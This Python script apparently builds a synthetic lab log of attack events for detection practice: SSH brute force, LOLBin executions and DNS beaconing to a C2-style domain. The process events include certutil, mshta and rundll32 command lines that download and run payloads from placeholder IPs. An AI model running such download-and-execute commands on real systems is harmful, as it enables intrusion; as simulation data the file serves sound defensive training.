import json
from datetime import datetime, timedelta, timezone

base = datetime.now(timezone.utc) - timedelta(minutes=20)
events = []

# 1. Brute-force SSH/Auth spike from 185.220.101.45 followed by a compromise
for i in range(12):
    events.append({
        "timestamp": (base + timedelta(seconds=i * 10)).isoformat(),
        "event_type": "auth",
        "action": "failure",
        "src_ip": "185.220.101.45",
        "dest_host": "web-prod-01",
        "user": "admin" if i < 8 else "deploy_svc",
        "auth_method": "ssh",
    })
events.append({
    "timestamp": (base + timedelta(seconds=130)).isoformat(),
    "event_type": "auth",
    "action": "success",
    "src_ip": "185.220.101.45",
    "dest_host": "web-prod-01",
    "user": "deploy_svc",
    "auth_method": "ssh",
})

# Normal baseline logins
for i, user in enumerate(["jdoe", "asmith", "mchen"]):
    events.append({
        "timestamp": (base + timedelta(minutes=3 + i)).isoformat(),
        "event_type": "auth",
        "action": "success",
        "src_ip": f"10.10.20.{15 + i}",
        "dest_host": "corp-dc-01",
        "user": user,
        "auth_method": "kerberos",
    })

# 2. Suspicious Living-off-the-Land / LOLBin executions
lolbins = [
    ("winword.exe", "cmd.exe", "cmd.exe /c certutil.exe -urlcache -split -f http://198.51.100.42/payload.dll C:\\Users\\Public\\update.dll", "jdoe"),
    ("explorer.exe", "mshta.exe", "mshta.exe http://203.0.113.88/stage2.hta", "asmith"),
    ("services.exe", "rundll32.exe", "rundll32.exe C:\\Users\\Public\\update.dll,DllRegisterServer", "SYSTEM"),
]
for idx, (parent, image, cmd, user) in enumerate(lolbins):
    events.append({
        "timestamp": (base + timedelta(minutes=6 + idx)).isoformat(),
        "event_type": "process_creation",
        "host": "workstation-14",
        "user": user,
        "parent_image": parent,
        "image": image,
        "command_line": cmd,
    })

# 3. Outbound DNS beaconing from compromised host
for i in range(75):
    events.append({
        "timestamp": (base + timedelta(minutes=10, seconds=i * 0.7)).isoformat(),
        "event_type": "dns",
        "src_ip": "10.10.20.44",
        "query": "c2-sync.updates-cdn-check.net" if i % 2 == 0 else "api.updates-cdn-check.net",
        "query_type": "TXT",
    })

with open("lab_events.log", "w", encoding="utf-8") as f:
    for e in events:
        f.write(json.dumps(e) + "\n")

print(f"Wrote {len(events)} events to lab_events.log")
